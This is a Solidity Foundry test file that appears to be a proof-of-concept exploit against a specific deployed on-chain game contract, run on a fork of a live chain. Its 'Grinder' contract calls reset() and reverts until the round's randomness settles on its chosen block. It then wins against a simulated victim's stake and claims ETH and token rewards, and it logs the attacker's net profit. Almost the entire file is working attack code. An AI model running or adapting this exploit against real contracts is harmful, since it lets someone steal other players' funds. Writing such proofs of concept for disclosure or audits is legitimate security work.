// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
interface VmF {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function roll(uint256) external;
    function warp(uint256) external;
    function prevrandao(bytes32) external;
    function setBlockhash(uint256, bytes32) external;
    function deal(address, uint256) external;
    function prank(address) external;
    function envString(string calldata) external view returns (string memory);
}
interface IGridF {
    function reset() external;
    function currentRoundId() external view returns (uint64);
    function deploy(uint8[] calldata) external payable;
    function deployFor(address, uint8[] calldata) external payable;
    function claimETH() external;
    function claimBEAN() external;
    function checkpoint(uint64) external;
    function getCurrentRoundInfo() external view returns (uint64,uint256,uint256,uint256,uint256,bool);
    function getRound(uint64) external view returns (uint256,uint256,uint256,uint256,uint8,address,uint256,uint256,bool);
    function getRoundDeployed(uint64) external view returns (uint256[25] memory);
    function userUnclaimedETH(address) external view returns (uint256);
    function userUnclaimedBEAN(address) external view returns (uint256);
    function MIN_DEPLOY() external view returns (uint256);
    function totalUnclaimed() external view returns (uint256);
}
interface IERC20F { function balanceOf(address) external view returns (uint256); }
contract Grinder {
    IGridF immutable grid;
    constructor(IGridF g) payable { grid=g; }
    receive() external payable {}
    function deploy(uint8[] calldata ids) external payable { grid.deploy{value:msg.value}(ids); }
    function settleIf(uint64 rid, uint8 wanted) external {
        grid.reset();
        (,,,,uint8 wb,,,,bool settled)=grid.getRound(rid);
        require(settled && wb==wanted, "unfavorable");
    }
    function claim() external { grid.claimETH(); }
    function claimB() external { grid.claimBEAN(); }
}
contract FreshTest {
    VmF constant vm = VmF(address(uint160(uint256(keccak256("hevm cheat code")))));
    IGridF constant GRID = IGridF(0x04aa48b2a431a8BB163A00003A37DB7f41209c5d);
    IERC20F constant MINE = IERC20F(0x16513005E80A20683b3527f977Ff74166F6Bcf73);
    uint256 constant PIN = 35808466;
    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);
    event log_named_address(string key, address val);
    function setUp() public {
        string memory rpc = vm.envString("MEGAETH_RPC");
        if (bytes(rpc).length==0) rpc="https://mainnet.megaeth.com/rpc";
        vm.createSelectFork(rpc, PIN);
    }
    function test_fresh_state() public {
        emit log_named_uint("currentRoundId", GRID.currentRoundId());
        (uint64 rid,uint256 st,uint256 et,uint256 td,,)=GRID.getCurrentRoundInfo();
        emit log_named_uint("roundId",rid); emit log_named_uint("start",st); emit log_named_uint("end",et); emit log_named_uint("totalDeployed",td);
        emit log_named_uint("eth_balance", address(GRID).balance);
        emit log_named_uint("MINE_grid", MINE.balanceOf(address(GRID)));
        emit log_named_uint("totalUnclaimed", GRID.totalUnclaimed());
        emit log_named_uint("minDeploy", GRID.MIN_DEPLOY());
    }
    function test_fresh_poc_grind() public {
        uint64 oldRound = GRID.currentRoundId();
        GRID.reset();
        uint64 roundId = GRID.currentRoundId();
        require(roundId==oldRound+1, "advance");
        (,uint256 startTime,uint256 endTime,,,)=GRID.getCurrentRoundInfo();
        uint256[25] memory dep = GRID.getRoundDeployed(roundId);
        uint8 ab=255; for(uint8 i=0;i<25;i++){ if(dep[i]==0){ab=i;break;} }
        uint256 minDeploy = GRID.MIN_DEPLOY();
        Grinder attacker = new Grinder{value:minDeploy}(GRID);
        uint8[] memory a = new uint8[](1); a[0]=ab;
        attacker.deploy{value:minDeploy}(a);
        address VICTIM=address(0xBEEF); vm.deal(VICTIM,0.05 ether);
        uint8[] memory vb=new uint8[](24); uint256 k;
        for(uint8 i=0;i<25;i++){ if(i!=ab) vb[k++]=i; }
        vm.prank(VICTIM); GRID.deploy{value:0.05 ether}(vb);
        vm.warp(endTime+1); vm.roll(block.number+1); vm.setBlockhash(block.number-1,bytes32(uint256(0x12345678)));
        bool settled;
        for(uint256 salt=1;salt<=200;salt++){
            vm.prevrandao(bytes32(salt));
            (bool ok,)=address(attacker).call(abi.encodeWithSelector(Grinder.settleIf.selector,roundId,ab));
            if(ok){settled=true;break;}
        }
        require(settled,"grind");
        uint256 beforeBal=address(attacker).balance;
        attacker.claim();
        uint256 payout=address(attacker).balance-beforeBal;
        emit log_named_uint("poc_stake",minDeploy);
        emit log_named_uint("poc_payout",payout);
        emit log_named_int("poc_net_wei", int256(payout)-int256(minDeploy));
        emit log_named_uint("poc_unclaimedBEAN", GRID.userUnclaimedBEAN(address(attacker)));
        attacker.claimB();
        emit log_named_uint("poc_MINE_after_claimBEAN", MINE.balanceOf(address(attacker)));
    }
    function test_self_only_economics() public {
        uint64 oldRound=GRID.currentRoundId();
        GRID.reset();
        uint64 roundId=GRID.currentRoundId();
        (,uint256 startTime,uint256 endTime,,,)=GRID.getCurrentRoundInfo();
        uint256 minDeploy=GRID.MIN_DEPLOY();
        Grinder attacker = new Grinder{value:minDeploy*25}(GRID);
        uint8[] memory all=new uint8[](25); for(uint8 i=0;i<25;i++) all[i]=i;
        attacker.deploy{value:minDeploy*25}(all);
        vm.warp(endTime+1); vm.roll(block.number+1); vm.setBlockhash(block.number-1,bytes32(uint256(0x12345678)));
        bool settled;
        for(uint256 salt=1;salt<=200;salt++){
            vm.prevrandao(bytes32(salt));
            (bool ok,)=address(attacker).call(abi.encodeWithSelector(Grinder.settleIf.selector,roundId,uint8(0)));
            if(ok){settled=true;break;}
        }
        require(settled,"grind");
        uint256 stake=minDeploy*25;
        uint256 beforeBal=address(attacker).balance;
        attacker.claim();
        uint256 payout=address(attacker).balance-beforeBal;
        emit log_named_uint("self_stake_25blocks",stake);
        emit log_named_uint("self_payout",payout);
        emit log_named_int("self_net_wei",int256(payout)-int256(stake));
        emit log_named_uint("self_unclaimedBEAN", GRID.userUnclaimedBEAN(address(attacker)));
        uint256 mb=MINE.balanceOf(address(attacker));
        attacker.claimB();
        emit log_named_uint("self_MINE_claimed", MINE.balanceOf(address(attacker))-mb);
    }
}
